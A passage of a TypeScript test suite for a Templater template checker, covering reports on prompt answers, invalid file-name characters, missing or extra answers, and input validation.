    const text = '<%*\nconst name = await tp.system.prompt("name");\nawait tp.file.rename(name);\nawait tp.file.move("folder/" + name);\n%>'
    const result = (await run({ path: 'new.md', text, answers: ['예산: 1분기'] })).text
    for (const line of [3, 4]) expect(result).toContain(`With these answers, line ${line}: the note name would contain ":", which a file name cannot contain, so it is refused. It comes from answer 1 "예산: 1분기".`)
    expect(result).not.toContain('Problems:')
    expect(result).not.toContain('replace_in_file')
    expect(result).not.toContain('HHmm')
  })
  it('reports missing and extra answers with correct plurals', async () => {
    const text = '<%* await tp.system.prompt("a"); await tp.system.prompt("b"); %>'
    expect((await run({ path: 'new.md', text, answers: ['a'] })).text).toContain('Not answered: ask 2 (line 1).')
    expect((await run({ path: 'new.md', text, answers: ['a', 'b', 'c'] })).text).toContain('1 answer more than the template asks was not used.')
    expect((await run({ path: 'new.md', text, answers: ['a', 'b', 'c', 'd'] })).text).toContain('2 answers more than the template asks were not used.')
  })
  it('rejects invalid answer inputs and folder paths', async () => {
    for (const answers of ['x', [1], Array(21).fill('x'), ['x'.repeat(201)]]) expect((await failure({ path: 'new.md', text: '', answers })).code).toBe('INVALID_ARGUMENT')
    expect((await failure({ path: entries.find(e => e.folder)!.path, answers: [] })).code).toBe('INVALID_ARGUMENT')
  })
  it('preserves the old report for a template without asks', async () => {
    const text = '<% 1 + 1 %>'
    const context = { path: 'Templates/a.md', text, draft: false, saved: true, setup: { ...setup(), templatesFolder: 'Templates' }, now: 'now' }
    expect(reportText(checkTemplate(text, { notePath: 'new.md', titleKnown: false, now: moment as unknown as MomentFactory, moment: moment as unknown as MomentFactory }), context)).toBe('Templates/a.md: 1 template command(s). No problems found by reading the code. The template was not run.\nValues if it runs now (now):\n- line 1: "1 + 1" = "2"')
  })
  it('reports unused answers for a template without tags', async () => {
    const result = (await run({ path: 'new.md', text: 'plain', answers: ['x'] })).text
    expect(result).toContain('There is no Templater code in it, so Templater has nothing to do here.\n1 answer more than the template asks was not used.')
  })
})


describe('second answer report review', () => {
  it('reports only newly refused filename characters', async () => {
    const text = '<%* const name = await tp.system.prompt("name"); await tp.file.rename("10:00 " + name); %>'
    const result = (await run({ path: 'new.md', text, answers: ['a/b'] })).text
    expect(result).toContain('the note name would contain "/"')
    expect(result).toContain('answer 1 "a/b"')
  })
  it('does not blame unrelated answers for filename characters', async () => {
    const text = '<%* const note = await tp.system.prompt("Note"); const kind = await tp.system.suggester(["Work"], ["work:task"]); await tp.file.rename(kind); %>'
    const result = (await run({ path: 'new.md', text, answers: ['ref: 1', 'Work'] })).text
    expect(result).toContain('It comes from the answers.')
    expect(result).not.toContain('It comes from answer 1')
  })
  it('matches actions by type and occurrence across passes', async () => {
    const text = '<%* const name = await tp.system.prompt("name"); setTimeout(name, 0); await tp.file.rename(name); %>'
    const result = (await run({ path: 'new.md', text, answers: ['Notes'] })).text
    expect(result).toContain('renames the note to "Notes"')
  })
})
